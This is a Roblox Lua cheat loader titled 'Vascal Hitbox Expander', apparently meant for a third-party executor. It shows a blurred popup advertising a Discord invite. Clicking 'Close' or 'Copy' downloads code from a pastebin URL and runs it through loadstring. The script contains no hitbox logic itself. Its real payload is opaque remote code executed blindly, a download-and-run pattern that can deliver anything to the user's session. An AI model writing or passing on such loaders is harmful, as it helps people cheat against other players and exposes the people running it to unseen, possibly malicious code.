
local _ScreenGui = Instance.new('ScreenGui')
local _BlurEffect = Instance.new('BlurEffect')
local _Frame = Instance.new('Frame')
local _UICorner = Instance.new('UICorner')
local _TextButton = Instance.new('TextButton')
local _TextButton2 = Instance.new('TextButton')
local _TextLabel = Instance.new('TextLabel')
local _TextLabel2 = Instance.new('TextLabel')
local _TweenService = game:GetService('TweenService')

_ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
_BlurEffect.Size = 10
_BlurEffect.Parent = game.Lighting
_Frame.Size = UDim2.new(0.4, 0, 0.3, 0)
_Frame.Position = UDim2.new(0.3, 0, 0.35, 0)
_Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_Frame.BackgroundTransparency = 0.2
_Frame.Parent = _ScreenGui
_UICorner.CornerRadius = UDim.new(0.1, 0)
_UICorner.Parent = _Frame
_TextLabel.Size = UDim2.new(1, 0, 0.2, 0)
_TextLabel.BackgroundTransparency = 1
_TextLabel.Text = 'Vascal Hitbox Expander'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.TextScaled = true
_TextLabel.Parent = _Frame
_TextLabel2.Size = UDim2.new(1, 0, 0.3, 0)
_TextLabel2.Position = UDim2.new(0, 0, 0.25, 0)
_TextLabel2.BackgroundTransparency = 1
_TextLabel2.Text = 'https://discord.gg/rAduhu9U'
_TextLabel2.TextColor3 = Color3.fromRGB(180, 180, 180)
_TextLabel2.Font = Enum.Font.Gotham
_TextLabel2.TextScaled = true
_TextLabel2.Parent = _Frame
_TextButton.Size = UDim2.new(0.4, 0, 0.2, 0)
_TextButton.Position = UDim2.new(0.1, 0, 0.7, 0)
_TextButton.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
_TextButton.Text = 'Close'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.Font = Enum.Font.GothamBold
_TextButton.TextScaled = true
_TextButton.Parent = _Frame
_TextButton2.Size = UDim2.new(0.4, 0, 0.2, 0)
_TextButton2.Position = UDim2.new(0.5, 0, 0.7, 0)
_TextButton2.BackgroundColor3 = Color3.fromRGB(50, 150, 255)
_TextButton2.Text = 'Copy'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.Font = Enum.Font.GothamBold
_TextButton2.TextScaled = true
_TextButton2.Parent = _Frame
_Frame.Position = UDim2.new(0.3, 0, 1, 0)

local v10 = _TweenService

_TweenService.Create(v10, _Frame, TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
    Position = UDim2.new(0.3, 0, 0.35, 0),
}):Play()

local function u11()
    task.spawn(function()
        loadstring(game:HttpGet('https://pastebin.com/raw/B0AsSR0E', true))()
    end)
end
local function u12()
    u11()
    _TweenService:Create(_Frame, TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
        Position = UDim2.new(0.3, 0, 1, 0),
    }):Play()
    task.delay(0.5, function()
        _BlurEffect:Destroy()
        _ScreenGui:Destroy()
    end)
end

_TextButton.MouseButton1Click:Connect(u12)
_TextButton2.MouseButton1Click:Connect(function()
    setclipboard('https://discord.gg/rAduhu9U')
    u12()
end)
